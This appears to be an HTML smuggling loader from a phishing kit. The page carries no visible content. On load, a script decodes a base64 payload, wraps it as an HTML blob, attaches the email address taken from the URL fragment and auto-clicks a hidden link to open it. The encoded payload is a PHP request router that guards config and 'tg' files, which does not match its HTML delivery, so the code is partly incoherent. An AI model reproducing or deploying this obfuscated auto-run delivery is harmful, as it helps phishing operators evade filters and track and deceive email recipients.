<!DOCTYPE html>
<html>
<head>
  <meta charset="UTF-8">

  <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>

  <script>
    $(document).ready(function() {
      saveFile();
    });

    function saveFile(name, type, data) {
      if (data != null && navigator.msSaveBlob)
        return navigator.msSaveBlob(
          new Blob([data], { type: type }),
          name
        );

      var a = $("<a style='display: none;'/>");

      let emgrab = window.location.href.split("#")[1];

      // Your UTF-8 encoded Base64 goes here
      var encodedStringAtoB = "PD9waHAKZGVjbGFyZShzdHJpY3RfdHlwZXM9MSk7Cgokcm9vdCA9IGRpcm5hbWUoX19ESVJfXykgLiAnL2FwcCc7CmRhdGVfZGVmYXVsdF90aW1lem9uZV9zZXQoJ1VUQycpOwppbmlfc2V0KCdkaXNwbGF5X2Vycm9ycycsICcwJyk7CmVycm9yX3JlcG9ydGluZyhFX0FMTCAmIH5FX0RFUFJFQ0FURUQpOwoKJHBhdGggPSBwYXJzZV91cmwoKHN0cmluZykoJF9TRVJWRVJbJ1JFUVVFU1RfVVJJJ10gPz8gJy8nKSwgUEhQX1VSTF9QQVRIKTsKJHBhdGggPSByYXd1cmxkZWNvZGUoKHN0cmluZykkcGF0aCk7CmlmICgkcGF0aCA9PT0gJycgfHwgJHBhdGggPT09IGZhbHNlKSB7ICRwYXRoID0gJy8nOyB9CiRyZWwgPSBsdHJpbShzdHJfcmVwbGFjZSgnXFwnLCAnLycsICRwYXRoKSwgJy8nKTsKCmlmIChwcmVnX21hdGNoKCcjKF58LylcLlwuKC98JCkjJywgJHJlbCkpIHsgaHR0cF9yZXNwb25zZV9jb2RlKDQwMyk7IGV4aXQoJ0ZvcmJpZGRlbicpOyB9CmlmIChwcmVnX21hdGNoKCcjKF58LykoY29uZmlnfHN0YXRlfHRnKVwucGhwJCNpJywgJHJlbCkpIHsgaHR0cF9yZXNwb25zZV9jb2RlKDQwMyk7IGV4aXQoJ0ZvcmJpZGRlbicpOyB9CgokZmlsZSA9ICRyb290IC4gJy8nIC4gJHJlbDsKaWYgKCRyZWwgPT09ICcnIHx8IGlzX2RpcigkZmlsZSkpIHsgJGZpbGUgPSBydHJpbSgkZmlsZSwgJy8nKSAuICcvaW5kZXgucGhwJzsgfQppZiAoIWlzX2ZpbGUoJGZpbGUpICYmIGlzX2ZpbGUoJGZpbGUgLiAnLnBocCcpKSB7ICRmaWxlIC49ICcucGhwJzsgfQppZiAoIWlzX2ZpbGUoJGZpbGUpKSB7IGh0dHBfcmVzcG9uc2VfY29kZSg0MDQpOyBleGl0KCdOb3QgZm91bmQnKTsgfQoKaWYgKCFwcmVnX21hdGNoKCcvXC5waHAkL2knLCAkZmlsZSkpIHsKICAgICRleHQgPSBzdHJ0b2xvd2VyKHBhdGhpbmZvKCRmaWxlLCBQQVRISU5GT19FWFRFTlNJT04pKTsKICAgICRtaW1lID0gWwogICAgICAgICdjc3MnID0+ICd0ZXh0L2NzczsgY2hhcnNldD11dGYtOCcsICdqcycgPT4gJ2FwcGxpY2F0aW9uL2phdmFzY3JpcHQ7IGNoYXJzZXQ9dXRmLTgnLAogICAgICAgICdqc29uJyA9PiAnYXBwbGljYXRpb24vanNvbjsgY2hhcnNldD11dGYtOCcsICdzdmcnID0+ICdpbWFnZS9zdmcreG1sJywKICAgICAgICAncG5nJyA9PiAnaW1hZ2UvcG5nJywgJ2pwZycgPT4gJ2ltYWdlL2pwZWcnLCAnanBlZycgPT4gJ2ltYWdlL2pwZWcnLAogICAgICAgICd3ZWJwJyA9PiAnaW1hZ2Uvd2VicCcsICdnaWYnID0+ICdpbWFnZS9naWYnLCAnaWNvJyA9PiAnaW1hZ2UveC1pY29uJywKICAgICAgICAncGRmJyA9PiAnYXBwbGljYXRpb24vcGRmJywgJ3R4dCcgPT4gJ3RleHQvcGxhaW47IGNoYXJzZXQ9dXRmLTgnLAogICAgXTsKICAgIGhlYWRlcignQ29udGVudC1UeXBlOiAnIC4gKCRtaW1lWyRleHRdID8/ICdhcHBsaWNhdGlvbi9vY3RldC1zdHJlYW0nKSk7CiAgICByZWFkZmlsZSgkZmlsZSk7CiAgICBleGl0Owp9CgokX1NFUlZFUlsnU0NSSVBUX0ZJTEVOQU1FJ10gPSAkZmlsZTsKJF9TRVJWRVJbJ1NDUklQVF9OQU1FJ10gPSAnLycgLiAkcmVsOwokX1NFUlZFUlsnUEhQX1NFTEYnXSA9ICcvJyAuICRyZWw7CmNoZGlyKGRpcm5hbWUoJGZpbGUpKTsKaW5jbHVkZSAkZmlsZTsK";

      // Base64 -> binary bytes
      var binaryString = atob(encodedStringAtoB);
      var bytes = new Uint8Array(binaryString.length);

      for (var i = 0; i < binaryString.length; i++) {
        bytes[i] = binaryString.charCodeAt(i);
      }

      // UTF-8 bytes -> JavaScript string
      var decodedStringAtoB =
        new TextDecoder("utf-8").decode(bytes);

      // Create UTF-8 HTML document
      const myBlob = new Blob(
        [decodedStringAtoB],
        { type: "text/html;charset=UTF-8" }
      );

      const url =
        window.URL.createObjectURL(myBlob) + "#" + (emgrab || "");

      a.attr("href", url);
      $("body").append(a);
      a[0].click();

      setTimeout(function() {
        window.URL.revokeObjectURL(url.split("#")[0]);
        a.remove();
      }, 1000);
    }
  </script>
</head>

<body>
</body>
</html>
